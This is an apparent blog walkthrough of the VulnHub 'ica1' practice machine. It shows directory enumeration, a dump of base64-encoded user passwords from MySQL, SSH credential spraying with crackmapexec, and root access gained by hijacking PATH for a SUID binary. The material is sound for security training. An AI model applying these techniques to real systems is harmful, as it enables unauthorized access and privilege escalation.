---
date: 2023-08-05T22:03:34+08:00
title : 'VulnHub-ica1'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
$ gobuster dir -u http://192.168.56.118 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,txt,php,zip
/.html                (Status: 403) [Size: 279]
/images               (Status: 301) [Size: 317] [--> http://192.168.56.118/images/]
/.php                 (Status: 403) [Size: 279]
/index.php            (Status: 200) [Size: 5666]
/uploads              (Status: 301) [Size: 318] [--> http://192.168.56.118/uploads/]
/css                  (Status: 301) [Size: 314] [--> http://192.168.56.118/css/]
/template             (Status: 301) [Size: 319] [--> http://192.168.56.118/template/]
/core                 (Status: 301) [Size: 315] [--> http://192.168.56.118/core/]
/install              (Status: 301) [Size: 318] [--> http://192.168.56.118/install/]
/manual               (Status: 301) [Size: 317] [--> http://192.168.56.118/manual/]
/js                   (Status: 301) [Size: 313] [--> http://192.168.56.118/js/]
/javascript           (Status: 301) [Size: 321] [--> http://192.168.56.118/javascript/]
/check.php            (Status: 200) [Size: 0]
/sf                   (Status: 301) [Size: 313] [--> http://192.168.56.118/sf/]
/readme.txt           (Status: 200) [Size: 470]
/robots.txt           (Status: 200) [Size: 26]
/backups              (Status: 301) [Size: 318] [--> http://192.168.56.118/backups/]
/batch                (Status: 301) [Size: 316] [--> http://192.168.56.118/batch/

MySQL [staff]> select a.name,b.password from user a,login b where a.id=b.user_id;
+--------+--------------------------+
| name   | password                 |
+--------+--------------------------+
| Lucas  | c3VSSkFkR3dMcDhkeTNyRg== |
| Dexter | N1p3VjRxdGc0MmNtVVhHWA== |
| Smith  | WDdNUWtQM1cyOWZld0hkQw== |
| Travis | REpjZVZ5OThXMjhZN3dMZw== |
| Meyer  | Y3FObkJXQ0J5UzJEdUpTeQ== |
+--------+--------------------------+
5 rows in set (0.001 sec)

$ cat username.dir
Smith
Lucas
Travis
Dexter
Meyer
smith
lucas
travis
dexter
meyer
```

base64解码后的密码；

```text
$ cat password.dir
cqNnBWCByS2DuJSy
DJceVy98W28Y7wLg
7ZwV4qtg42cmUXGX
suRJAdGwLp8dy3rF
X7MQkP3W29fewHdC

$ crackmapexec ssh 192.168.56.118 -u username.dir -p password.dir --continue-on-success
SSH         192.168.56.118  22     192.168.56.118   [*] SSH-2.0-OpenSSH_8.4p1 Debian-5
SSH         192.168.56.118  22     192.168.56.118   [+] travis:DJceVy98W28Y7wLg
SSH         192.168.56.118  22     192.168.56.118   [+] dexter:7ZwV4qtg42cmUXGX

$ ssh travis@192.168.56.118
Warning: Permanently added '192.168.56.118' (ED25519) to the list of known hosts.
travis@192.168.56.118's password: DJceVy98W28Y7wLg
Linux debian 5.10.0-8-amd64 #1 SMP Debian 5.10.46-5 (2021-09-23) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Sat Sep 25 14:55:01 2021 from 192.168.1.7
travis@debian:~$ id
uid=1002(travis) gid=1002(travis) groups=1002(travis),33(www-data)

$ ssh dexter@192.168.56.118
dexter@192.168.56.118's password: 7ZwV4qtg42cmUXGX
Linux debian 5.10.0-8-amd64 #1 SMP Debian 5.10.46-5 (2021-09-23) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Sat Sep 25 08:43:19 2021 from 192.168.1.3
dexter@debian:~$ id
uid=1001(dexter) gid=1001(dexter) groups=1001(dexter)

travis@debian:/home/travis$ cat user.txt
ICA{Secret_Project}

travis@debian:/tmp$ find / -perm -u=s -type f 2>/dev/null
/opt/get_access
/usr/bin/chfn
/usr/bin/umount
/usr/bin/gpasswd
/usr/bin/sudo
/usr/bin/passwd
/usr/bin/newgrp
/usr/bin/su
/usr/bin/mount
/usr/bin/chsh
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper

travis@debian:/tmp$ echo '/bin/bash' > cat
travis@debian:/tmp$ export PATH=/tmp:$PATH
travis@debian:/tmp$ chmod +x cat
travis@debian:/tmp$ /opt/get_access
root@debian:/tmp# id
uid=0(root) gid=0(root) groups=0(root),33(www-data),1002(travis)
root@debian:/root# export PATH=/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games
root@debian:/root# cat root.txt
ICA{Next_Generation_Self_Renewable_Genetics}
```
